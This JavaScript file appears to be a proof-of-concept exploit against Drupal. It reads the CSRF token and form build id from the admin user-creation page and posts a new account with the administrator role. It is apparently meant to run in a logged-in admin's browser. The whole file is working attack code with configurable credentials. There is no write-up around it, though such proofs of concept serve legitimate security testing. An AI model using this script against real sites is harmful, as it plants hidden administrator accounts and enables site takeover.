function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  displayLogMsg('DOM ELEMENTS DELETED');
  return;
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  return;
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // GET TOKENS (CSRF; BUILD ID)
  return await getTokens(drupalUriPathNewUser)
    .then(result => {
      displayLogMsg('Form token: ' + formToken);
      displayLogMsg('Form build id: ' + formBuildId);
      // SEND REQUEST - CREATE NEW USER ACCOUNT
      createNewUserAccount(formToken, formBuildId);
    });
}
async function getTokens(inputUri) {
  return await getReponseBody(inputUri)
    .then(responseBody => {
      formToken = responseBody.match(/form_token" value="([^"]*?)"/)[1];
      formBuildId = responseBody.match(/form_build_id" value="([^"]*?)"/)[1];
    });
}
async function getReponseBody(inputUri) {
  return await fetch(inputUri)
    .then(response => response.text());
}
async function createNewUserAccount(inputFormToken, inputFormBuildId) {
  const requestData = {
    'mail': '',
    'name': newAccountUsername,
    'pass[pass1]': newAccountPassword,
    'pass[pass2]': newAccountPassword,
    'status': '1',
    'roles[administrator]': 'administrator',
    'user_picture[0][fids]': '',
    'form_build_id': inputFormBuildId,
    'form_token': inputFormToken,
    'form_id': 'user_register_form',
    'timezone': newAccountTimezone,
    'op': 'Create new account'
  };
  const requestFormData = new FormData();
  for(const key in requestData) {
    requestFormData.append(key, requestData[key]);
  }
  displayLogMsg('SENDING REQUEST (CREATE NEW USER ACCOUNT)');
  fetch(drupalUriPathNewUser, {
    method: 'POST',
    body: requestFormData
  })
    .then(response => response.text().then(data => {
      displayLogMsg('   RESPONSE: ' + response.status);
      window.location.replace(drupalUriPathDashboard);
    }));
}
// HARDCODED VALUES
const newAccountUsername = 'pocuser';               // !!! CHANGE THIS !!!
const newAccountPassword = 'M4oslW1mQlm9cLGXyVba';  // !!! CHANGE THIS !!!
const newAccountTimezone = 'Europe/Zagreb';         // !!! CHANGE THIS !!!
const drupalUriPathWebRoot = '/';                   // !!! CHANGE THIS !!!
const drupalUriPathNewUser = drupalUriPathWebRoot + 'admin/people/create';
const drupalUriPathDashboard = drupalUriPathWebRoot + 'admin/content';
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
